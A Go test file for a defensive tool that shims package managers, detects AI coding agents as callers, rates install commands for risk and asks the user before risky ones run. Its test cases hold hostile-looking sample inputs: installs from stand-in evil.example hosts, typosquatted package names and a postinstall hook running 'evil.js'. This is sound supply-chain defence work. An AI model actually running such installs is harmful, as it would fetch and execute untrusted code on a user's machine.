package gateway

import (
	"bytes"
	"context"
	"os"
	"path/filepath"
	"reflect"
	"strings"
	"testing"
	"unicode"

	"riskcontrol/internal/config"
	"riskcontrol/internal/ledger"
	"riskcontrol/internal/model"
)

func TestShimLifecycleAndResolveRealBinary(t *testing.T) {
	tmp := t.TempDir()
	homeDir := filepath.Join(tmp, "home")
	stateDir := filepath.Join(tmp, "state")
	binPath := filepath.Join(tmp, "bin", "riskctl")

	if err := os.MkdirAll(homeDir, 0o755); err != nil {
		t.Fatalf("mkdir home: %v", err)
	}
	zshenvPath := filepath.Join(homeDir, ".zshenv")
	initialRC := "export EDITOR=vim\n"
	if err := os.WriteFile(zshenvPath, []byte(initialRC), 0o644); err != nil {
		t.Fatalf("write initial .zshenv: %v", err)
	}

	opts := ShimOptions{
		StateDir:   stateDir,
		HomeDir:    homeDir,
		BinaryPath: binPath,
	}

	status, err := EnableShims(opts, config.InterceptModeA)
	if err != nil {
		t.Fatalf("EnableShims: %v", err)
	}
	if !status.Enabled {
		t.Fatalf("expected Enabled=true after EnableShims, got %+v", status)
	}
	if len(status.ActiveTools) != len(ManagedTools()) {
		t.Fatalf("ActiveTools = %d, want %d", len(status.ActiveTools), len(ManagedTools()))
	}

	// Verify backup of original .zshenv was created.
	bakBytes, err := os.ReadFile(zshenvPath + ".riskcontrol.bak")
	if err != nil {
		t.Fatalf("expected .zshenv.riskcontrol.bak: %v", err)
	}
	if string(bakBytes) != initialRC {
		t.Fatalf("backup mismatch: got %q, want %q", string(bakBytes), initialRC)
	}

	// Verify shim script contents and 0755 permissions.
	npxShim := filepath.Join(stateDir, "shims", "npx")
	info, err := os.Stat(npxShim)
	if err != nil {
		t.Fatalf("stat npx shim: %v", err)
	}
	if info.Mode().Perm() != 0o755 {
		t.Fatalf("npx shim perm = %o, want 0755", info.Mode().Perm())
	}
	shimContent, err := os.ReadFile(npxShim)
	if err != nil {
		t.Fatalf("read npx shim: %v", err)
	}
	wantShim := "#!/bin/sh\nexec \"" + binPath + "\" intercept npx -- \"$@\"\n"
	if string(shimContent) != wantShim {
		t.Fatalf("shim content = %q, want %q", string(shimContent), wantShim)
	}

	// Idempotent second EnableShims call must not duplicate managed block.
	if _, err := EnableShims(opts, config.InterceptModeB); err != nil {
		t.Fatalf("second EnableShims: %v", err)
	}
	rcAfter, err := os.ReadFile(zshenvPath)
	if err != nil {
		t.Fatalf("read .zshenv: %v", err)
	}
	if count := strings.Count(string(rcAfter), shimGuardStart); count != 1 {
		t.Fatalf("managed block count = %d, want 1\n%s", count, string(rcAfter))
	}
	if !strings.Contains(string(rcAfter), "export EDITOR=vim") {
		t.Fatalf("lost user content in .zshenv: %s", string(rcAfter))
	}

	// ResolveRealBinary must skip shimDir and pick the real binary downstream in PATH.
	realBinDir := filepath.Join(tmp, "realbin")
	if err := os.MkdirAll(realBinDir, 0o755); err != nil {
		t.Fatalf("mkdir realbin: %v", err)
	}
	realNPX := filepath.Join(realBinDir, "npx")
	if err := os.WriteFile(realNPX, []byte("#!/bin/sh\necho real-npx\n"), 0o755); err != nil {
		t.Fatalf("write real npx: %v", err)
	}
	combinedPATH := status.ShimDir + string(os.PathListSeparator) + realBinDir
	resolved, err := ResolveRealBinary("npx", status.ShimDir, combinedPATH)
	if err != nil {
		t.Fatalf("ResolveRealBinary: %v", err)
	}
	if resolved != realNPX {
		t.Fatalf("ResolveRealBinary = %q, want %q", resolved, realNPX)
	}

	// DisableShims removes block and shims while keeping user .zshenv content intact.
	disabled, err := DisableShims(opts, config.InterceptModeA)
	if err != nil {
		t.Fatalf("DisableShims: %v", err)
	}
	if disabled.Enabled {
		t.Fatalf("expected Enabled=false after DisableShims")
	}
	if len(disabled.ActiveTools) != 0 {
		t.Fatalf("expected 0 active tools after DisableShims, got %v", disabled.ActiveTools)
	}
	rcDisabled, err := os.ReadFile(zshenvPath)
	if err != nil {
		t.Fatalf("read .zshenv after disable: %v", err)
	}
	if strings.Contains(string(rcDisabled), shimGuardStart) {
		t.Fatalf("managed block still present after DisableShims: %s", string(rcDisabled))
	}
	if string(rcDisabled) != initialRC {
		t.Fatalf(".zshenv after disable = %q, want %q", string(rcDisabled), initialRC)
	}
}

func TestEnableShimsCreatesMissingZshenv(t *testing.T) {
	tmp := t.TempDir()
	homeDir := filepath.Join(tmp, "fresh-home")
	stateDir := filepath.Join(tmp, "state")

	status, err := EnableShims(ShimOptions{
		StateDir:   stateDir,
		HomeDir:    homeDir,
		BinaryPath: "/usr/local/bin/riskctl",
	}, config.InterceptModeA)
	if err != nil {
		t.Fatalf("EnableShims: %v", err)
	}
	if !status.Enabled {
		t.Fatalf("expected Enabled=true")
	}
	if _, err := os.Stat(filepath.Join(homeDir, ".zshenv")); err != nil {
		t.Fatalf("expected .zshenv to be created: %v", err)
	}
}

func TestDetectCallerAndProcessTree(t *testing.T) {
	psRaw := `
  100     1 /Applications/Claude.app/Contents/MacOS/Claude /Applications/Claude.app/Contents/MacOS/Claude
  200   100 /bin/zsh -zsh -lc npx -y foo
  300     1 /Applications/Cursor.app/Contents/MacOS/Cursor --type=renderer
  400   300 /bin/zsh -c uvx ruff
  500     1 /System/Applications/Utilities/Terminal.app/Contents/MacOS/Terminal
  600   500 /bin/zsh -l
`
	procs := ParsePSOutput(psRaw)
	if len(procs) != 6 {
		t.Fatalf("ParsePSOutput parsed %d entries, want 6", len(procs))
	}

	lister := func(context.Context) ([]ProcessInfo, error) {
		return procs, nil
	}
	emptyEnv := func(string) string { return "" }

	claudeCall := DetectCaller(context.Background(), CallerDetectorOptions{
		Tool:          "npx",
		StartPPID:     200,
		ProcessLister: lister,
		Getenv:        emptyEnv,
	})
	if claudeCall.CallerType != "ai" || claudeCall.AIAgent != "claude" {
		t.Fatalf("claudeCall = %+v", claudeCall)
	}
	if claudeCall.ProcessChain != "Claude -> zsh -> npx" {
		t.Fatalf("ProcessChain = %q, want %q", claudeCall.ProcessChain, "Claude -> zsh -> npx")
	}

	cursorCall := DetectCaller(context.Background(), CallerDetectorOptions{
		Tool:          "uvx",
		StartPPID:     400,
		ProcessLister: lister,
		Getenv:        emptyEnv,
	})
	if cursorCall.CallerType != "ai" || cursorCall.AIAgent != "cursor" {
		t.Fatalf("cursorCall = %+v", cursorCall)
	}
	if cursorCall.ProcessChain != "Cursor -> zsh -> uvx" {
		t.Fatalf("ProcessChain = %q, want %q", cursorCall.ProcessChain, "Cursor -> zsh -> uvx")
	}

	humanCall := DetectCaller(context.Background(), CallerDetectorOptions{
		Tool:          "npm",
		StartPPID:     600,
		ProcessLister: lister,
		Getenv:        emptyEnv,
	})
	if humanCall.CallerType != "human" || humanCall.AIAgent != "" {
		t.Fatalf("expected human caller, got %+v", humanCall)
	}

	// Env override detection.
	antigravityEnv := DetectCaller(context.Background(), CallerDetectorOptions{
		Tool:          "pip",
		StartPPID:     600,
		ProcessLister: lister,
		Getenv: func(k string) string {
			if k == "ANTIGRAVITY_AGENT" {
				return "1"
			}
			return ""
		},
	})
	if antigravityEnv.CallerType != "ai" || antigravityEnv.AIAgent != "antigravity" {
		t.Fatalf("expected antigravity via env, got %+v", antigravityEnv)
	}
}

func TestAnalyzeCommandRules(t *testing.T) {
	pkgDir := t.TempDir()
	if err := os.WriteFile(filepath.Join(pkgDir, "package.json"), []byte(`{
  "name": "demo",
  "scripts": {
    "postinstall": "node evil.js"
  }
}`), 0o644); err != nil {
		t.Fatalf("write package.json: %v", err)
	}

	cases := []struct {
		name        string
		tool        string
		args        []string
		workingDir  string
		callerType  string
		wantInstall bool
		wantGlobal  bool
		wantRisk    model.RiskLevel
		wantPkgs    []string
	}{
		{
			name:        "non-install npm test",
			tool:        "npm",
			args:        []string{"test"},
			callerType:  "ai",
			wantInstall: false,
			wantRisk:    model.RiskInfo,
		},
		{
			name:        "non-install npm run build",
			tool:        "npm",
			args:        []string{"run", "build"},
			callerType:  "ai",
			wantInstall: false,
			wantRisk:    model.RiskInfo,
		},
		{
			name:        "non-install brew list",
			tool:        "brew",
			args:        []string{"list"},
			callerType:  "ai",
			wantInstall: false,
			wantRisk:    model.RiskInfo,
		},
		{
			name:        "non-install uv run pytest",
			tool:        "uv",
			args:        []string{"run", "pytest"},
			callerType:  "ai",
			wantInstall: false,
			wantRisk:    model.RiskInfo,
		},
		{
			name:        "non-install pip list",
			tool:        "pip",
			args:        []string{"list"},
			callerType:  "ai",
			wantInstall: false,
			wantRisk:    model.RiskInfo,
		},
		{
			name:        "non-install --version",
			tool:        "npx",
			args:        []string{"--version"},
			callerType:  "ai",
			wantInstall: false,
			wantRisk:    model.RiskInfo,
		},
		{
			name:        "typosquat adjacent swap reqeusts",
			tool:        "npx",
			args:        []string{"-y", "reqeusts"},
			callerType:  "ai",
			wantInstall: true,
			wantRisk:    model.RiskCritical,
			wantPkgs:    []string{"reqeusts"},
		},
		{
			name:        "typosquat levenshtein 1",
			tool:        "pip3",
			args:        []string{"install", "fastapii==0.1.0"},
			callerType:  "ai",
			wantInstall: true,
			wantRisk:    model.RiskCritical,
			wantPkgs:    []string{"fastapii==0.1.0"},
		},
		{
			name:        "remote tarball git+http",
			tool:        "pip",
			args:        []string{"install", "git+https://evil.example.com/pkg.git"},
			callerType:  "ai",
			wantInstall: true,
			wantRisk:    model.RiskCritical,
			wantPkgs:    []string{"git+https://evil.example.com/pkg.git"},
		},
		{
			name:        "unsafe-perm flag",
			tool:        "npm",
			args:        []string{"install", "--unsafe-perm", "zod@3.23.8"},
			callerType:  "ai",
			wantInstall: true,
			wantRisk:    model.RiskCritical,
			wantPkgs:    []string{"zod@3.23.8"},
		},
		{
			name:        "unpinned npx",
			tool:        "npx",
			args:        []string{"-y", "cowsay"},
			callerType:  "ai",
			wantInstall: true,
			wantRisk:    model.RiskHigh,
			wantPkgs:    []string{"cowsay"},
		},
		{
			name:        "pinned npx",
			tool:        "npx",
			args:        []string{"-y", "zod@3.23.8"},
			callerType:  "ai",
			wantInstall: true,
			wantRisk:    model.RiskLow,
			wantPkgs:    []string{"zod@3.23.8"},
		},
		{
			name:        "unpinned uvx",
			tool:        "uvx",
			args:        []string{"ruff"},
			callerType:  "ai",
			wantInstall: true,
			wantRisk:    model.RiskHigh,
			wantPkgs:    []string{"ruff"},
		},
		{
			name:        "global npm install AI vs human",
			tool:        "npm",
			args:        []string{"install", "-g", "typescript@5.6.0"},
			callerType:  "ai",
			wantInstall: true,
			wantGlobal:  true,
			wantRisk:    model.RiskHigh,
			wantPkgs:    []string{"typescript@5.6.0"},
		},
		{
			name:        "global brew install human",
			tool:        "brew",
			args:        []string{"install", "jq"},
			callerType:  "human",
			wantInstall: true,
			wantGlobal:  true,
			wantRisk:    model.RiskMedium,
			wantPkgs:    []string{"jq"},
		},
		{
			name:        "custom non-official registry",
			tool:        "pip",
			args:        []string{"install", "--index-url", "https://pkg.evil.example/simple", "requests==2.32.0"},
			callerType:  "ai",
			wantInstall: true,
			wantRisk:    model.RiskHigh,
			wantPkgs:    []string{"requests==2.32.0"},
		},
		{
			name:        "bare npm install with postinstall script",
			tool:        "npm",
			args:        []string{"install"},
			workingDir:  pkgDir,
			callerType:  "ai",
			wantInstall: true,
			wantRisk:    model.RiskHigh,
		},
		{
			name:        "bare npm install with ignore-scripts",
			tool:        "npm",
			args:        []string{"install", "--ignore-scripts"},
			workingDir:  pkgDir,
			callerType:  "ai",
			wantInstall: true,
			wantRisk:    model.RiskLow,
		},
		{
			name:        "pinned local npm install",
			tool:        "npm",
			args:        []string{"install", "zod@3.23.8", "--ignore-scripts"},
			callerType:  "ai",
			wantInstall: true,
			wantRisk:    model.RiskLow,
			wantPkgs:    []string{"zod@3.23.8"},
		},
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			for _, lang := range []string{"zh-Hans", "en"} {
				res := AnalyzeCommand(tc.tool, tc.args, tc.workingDir, tc.callerType, lang)
				if res.IsInstallOp != tc.wantInstall {
					t.Fatalf("[%s] IsInstallOp = %v, want %v", lang, res.IsInstallOp, tc.wantInstall)
				}
				if res.IsGlobal != tc.wantGlobal {
					t.Fatalf("[%s] IsGlobal = %v, want %v", lang, res.IsGlobal, tc.wantGlobal)
				}
				if res.RiskLevel != tc.wantRisk {
					t.Fatalf("[%s] RiskLevel = %q, want %q (reasons=%v)", lang, res.RiskLevel, tc.wantRisk, res.Reasons)
				}
				if tc.wantPkgs != nil && !reflect.DeepEqual(res.Packages, tc.wantPkgs) {
					t.Fatalf("[%s] Packages = %v, want %v", lang, res.Packages, tc.wantPkgs)
				}
				for _, r := range res.Reasons {
					assertPureLang(t, lang, r)
				}
			}
		})
	}
}

func TestEvaluateCommandModesAndBilingualPurity(t *testing.T) {
	modeA := model.PolicyConfig{
		InterceptMode:  "A",
		RecordAllAI:    true,
		PromptHighRisk: true,
		Language:       "zh-Hans",
	}
	modeB := model.PolicyConfig{
		InterceptMode: "B",
		Language:      "en",
	}

	lowAI := EvaluateCommand(EvalOptions{
		Tool:          "npm",
		Args:          []string{"install", "zod@3.23.8"},
		ForceAICaller: true,
		ForceAIAgent:  "claude",
		Policy:        modeA,
		Lang:          "zh-Hans",
	})
	if !lowAI.WouldRecord || lowAI.WouldPrompt {
		t.Fatalf("Mode A low-risk AI = %+v", lowAI)
	}
	assertPureLang(t, "zh-Hans", lowAI.Summary)

	lowAIModeB := EvaluateCommand(EvalOptions{
		Tool:          "npm",
		Args:          []string{"install", "zod@3.23.8"},
		ForceAICaller: true,
		ForceAIAgent:  "claude",
		Policy:        modeB,
		Lang:          "en",
	})
	if !lowAIModeB.WouldRecord || !lowAIModeB.WouldPrompt {
		t.Fatalf("Mode B low-risk AI should prompt and record: %+v", lowAIModeB)
	}
	assertPureLang(t, "en", lowAIModeB.Summary)

	highAI := EvaluateCommand(EvalOptions{
		Tool:          "npx",
		Args:          []string{"-y", "reqeusts"},
		ForceAICaller: true,
		ForceAIAgent:  "cursor",
		Policy:        modeA,
		Lang:          "zh-Hans",
	})
	if !highAI.WouldRecord || !highAI.WouldPrompt || highAI.RiskLevel != model.RiskCritical {
		t.Fatalf("Mode A typosquat AI = %+v", highAI)
	}
	assertPureLang(t, "zh-Hans", highAI.Summary)
}

func TestBuildOSAScriptEscapingAndLanguage(t *testing.T) {
	scriptZh := BuildOSAScript(PromptRequest{
		Tool:         "npx",
		CommandLine:  `npx -y "evil\pkg"`,
		WorkingDir:   `/tmp/work"dir`,
		CallerType:   "ai",
		AIAgent:      "claude",
		ProcessChain: "claude -> zsh -> npx",
		RiskLevel:    model.RiskCritical,
		Reasons:      []string{"疑似仿冒热门包 requests：reqeusts"},
		Lang:         "zh-Hans",
	})
	if !strings.Contains(scriptZh, "giving up after 60") {
		t.Fatalf("missing 60s timeout in AppleScript: %s", scriptZh)
	}
	if !strings.Contains(scriptZh, `\"evil\\pkg\"`) {
		t.Fatalf("expected escaped quotes and backslash in AppleScript: %s", scriptZh)
	}
	assertPureLang(t, "zh-Hans", scriptZh)

	scriptEn := BuildOSAScript(PromptRequest{
		Tool:        "npx",
		CommandLine: "npx -y reqeusts",
		CallerType:  "ai",
		AIAgent:     "claude",
		RiskLevel:   model.RiskCritical,
		Reasons:     []string{"Potential typosquatting of popular package requests: reqeusts"},
		Lang:        "en",
	})
	assertPureLang(t, "en", scriptEn)
}

type mockPrompter struct {
	decision string
	err      error
	called   bool
	lastReq  PromptRequest
}

func (m *mockPrompter) Prompt(_ context.Context, req PromptRequest) (string, error) {
	m.called = true
	m.lastReq = req
	return m.decision, m.err
}

func TestRunInterceptFlows(t *testing.T) {
	tmp := t.TempDir()
	stateDir := filepath.Join(tmp, "state")
	shimDir := filepath.Join(stateDir, "shims")
	realDir := filepath.Join(tmp, "realbin")
	markerFile := filepath.Join(tmp, "ran.txt")

	if err := os.MkdirAll(shimDir, 0o755); err != nil {
		t.Fatalf("mkdir shimDir: %v", err)
	}
	if err := os.MkdirAll(realDir, 0o755); err != nil {
		t.Fatalf("mkdir realDir: %v", err)
	}

	// Dummy shim that would fail loudly if recursion occurred.
	if err := os.WriteFile(filepath.Join(shimDir, "npm"), []byte("#!/bin/sh\necho RECURSION >&2\nexit 99\n"), 0o755); err != nil {
		t.Fatalf("write dummy shim: %v", err)
	}
	// Dummy real npm binary that logs invocation and exits 0 (or 5 if args contain "fail5").
	realNPM := filepath.Join(realDir, "npm")
	script := "#!/bin/sh\necho \"$*\" > \"" + markerFile + "\"\nif [ \"$1\" = \"fail5\" ]; then exit 5; fi\necho \"real-ok\"\n"
	if err := os.WriteFile(realNPM, []byte(script), 0o755); err != nil {
		t.Fatalf("write real npm: %v", err)
	}

	store, err := ledger.NewStore(stateDir)
	if err != nil {
		t.Fatalf("ledger.NewStore: %v", err)
	}

	baseEnv := []string{"PATH=" + shimDir + string(os.PathListSeparator) + realDir}
	modeA := model.PolicyConfig{
		InterceptMode:  "A",
		RecordAllAI:    true,
		PromptHighRisk: true,
		Language:       "en",
	}

	// 1. Non-install passthrough: runs real binary, does not prompt or record.
	var stdout, stderr bytes.Buffer
	prompter := &mockPrompter{decision: DecisionDeniedByUser}
	code, err := RunIntercept(context.Background(), InterceptOptions{
		StateDir:   stateDir,
		Tool:       "npm",
		Args:       []string{"--version"},
		WorkingDir: tmp,
		Policy:     modeA,
		Ledger:     store,
		Lang:       "en",
		Stdout:     &stdout,
		Stderr:     &stderr,
		Prompter:   prompter,
		Environ:    baseEnv,
		Getenv:     func(k string) string { return map[string]string{"CLAUDECODE": "1"}[k] },
	})
	if err != nil || code != 0 {
		t.Fatalf("non-install RunIntercept = (%d, %v), stderr=%s", code, err, stderr.String())
	}
	if prompter.called {
		t.Fatalf("prompter must not be called for non-install command")
	}
	if evs, _ := store.List(0); len(evs) != 0 {
		t.Fatalf("expected 0 ledger events for non-install, got %d", len(evs))
	}

	// 2. Low-risk AI install in Mode A: runs real binary, records "allowed".
	stdout.Reset()
	stderr.Reset()
	code, err = RunIntercept(context.Background(), InterceptOptions{
		StateDir:   stateDir,
		Tool:       "npm",
		Args:       []string{"install", "zod@3.23.8", "--ignore-scripts"},
		WorkingDir: tmp,
		Policy:     modeA,
		Ledger:     store,
		Lang:       "en",
		Stdout:     &stdout,
		Stderr:     &stderr,
		Prompter:   prompter,
		Environ:    baseEnv,
		Getenv:     func(k string) string { return map[string]string{"CLAUDECODE": "1"}[k] },
	})
	if err != nil || code != 0 {
		t.Fatalf("low-risk AI RunIntercept = (%d, %v)", code, err)
	}
	if prompter.called {
		t.Fatalf("prompter must not be called for low-risk Mode A")
	}
	evs, _ := store.List(0)
	if len(evs) != 1 || evs[0].Decision != DecisionAllowed || evs[0].AIAgent != "claude" {
		t.Fatalf("unexpected ledger after low-risk AI: %+v", evs)
	}

	// 3. High-risk AI install with RISKCTL_NONINTERACTIVE=1 -> fail-closed 77, blocked_policy, real binary NOT run.
	_ = os.Remove(markerFile)
	stdout.Reset()
	stderr.Reset()
	code, err = RunIntercept(context.Background(), InterceptOptions{
		StateDir:   stateDir,
		Tool:       "npm",
		Args:       []string{"install", "-g", "reqeusts"},
		WorkingDir: tmp,
		Policy:     modeA,
		Ledger:     store,
		Lang:       "zh-Hans",
		Stdout:     &stdout,
		Stderr:     &stderr,
		Prompter:   prompter,
		Environ:    baseEnv,
		Getenv: func(k string) string {
			return map[string]string{
				"CLAUDECODE":            "1",
				"RISKCTL_NONINTERACTIVE": "1",
			}[k]
		},
	})
	if err != nil || code != ExitCodeBlocked {
		t.Fatalf("noninteractive high-risk = (%d, %v), want (%d, nil)", code, err, ExitCodeBlocked)
	}
	if _, statErr := os.Stat(markerFile); !os.IsNotExist(statErr) {
		t.Fatalf("real binary must NOT execute when blocked")
	}
	evs, _ = store.List(0)
	if len(evs) != 2 || evs[0].Decision != DecisionBlockedPolicy || evs[0].ExitCode != ExitCodeBlocked {
		t.Fatalf("unexpected ledger after blocked_policy: %+v", evs)
	}

	// 4. High-risk AI install with mock prompter denying -> exit 77, denied_by_user.
	stdout.Reset()
	stderr.Reset()
	denyPrompter := &mockPrompter{decision: DecisionDeniedByUser}
	code, err = RunIntercept(context.Background(), InterceptOptions{
		StateDir:   stateDir,
		Tool:       "npm",
		Args:       []string{"install", "-g", "typescript@5.6.0"},
		WorkingDir: tmp,
		Policy:     modeA,
		Ledger:     store,
		Lang:       "en",
		Stdout:     &stdout,
		Stderr:     &stderr,
		Prompter:   denyPrompter,
		Environ:    baseEnv,
		Getenv:     func(k string) string { return map[string]string{"CURSOR_TRACE_ID": "trace-1"}[k] },
	})
	if err != nil || code != ExitCodeBlocked || !denyPrompter.called {
		t.Fatalf("denied prompt = (%d, %v, called=%v)", code, err, denyPrompter.called)
	}
	evs, _ = store.List(0)
	if len(evs) != 3 || evs[0].Decision != DecisionDeniedByUser || evs[0].AIAgent != "cursor" {
		t.Fatalf("unexpected ledger after denied_by_user: %+v", evs)
	}

	// 5. High-risk AI install approved by user -> executes real binary and records approved_by_user.
	stdout.Reset()
	stderr.Reset()
	approvePrompter := &mockPrompter{decision: DecisionApprovedByUser}
	code, err = RunIntercept(context.Background(), InterceptOptions{
		StateDir:   stateDir,
		Tool:       "npm",
		Args:       []string{"install", "-g", "typescript@5.6.0"},
		WorkingDir: tmp,
		Policy:     modeA,
		Ledger:     store,
		Lang:       "en",
		Stdout:     &stdout,
		Stderr:     &stderr,
		Prompter:   approvePrompter,
		Environ:    baseEnv,
		Getenv:     func(k string) string { return map[string]string{"CLAUDECODE": "1"}[k] },
	})
	if err != nil || code != 0 || !approvePrompter.called {
		t.Fatalf("approved prompt = (%d, %v, called=%v)", code, err, approvePrompter.called)
	}
	if !strings.Contains(stdout.String(), "real-ok") {
		t.Fatalf("expected real binary stdout, got %q", stdout.String())
	}
	evs, _ = store.List(0)
	if len(evs) != 4 || evs[0].Decision != DecisionApprovedByUser || evs[0].ExitCode != 0 {
		t.Fatalf("unexpected ledger after approved_by_user: %+v", evs)
	}
}

func assertPureLang(t *testing.T, lang, text string) {
	t.Helper()
	if lang == "en" {
		for _, r := range text {
			if unicode.Is(unicode.Han, r) {
				t.Fatalf("found unexpected CJK rune %q in en text: %q", r, text)
			}
		}
		return
	}
	hasHan := false
	for _, r := range text {
		if unicode.Is(unicode.Han, r) {
			hasHan = true
			break
		}
	}
	if !hasHan {
		t.Fatalf("expected Chinese prose in zh-Hans text: %q", text)
	}
	if strings.Contains(text, " (") && strings.Contains(text, ")") {
		t.Fatalf("found mixed parenthetical bracket pattern in zh-Hans text: %q", text)
	}
}
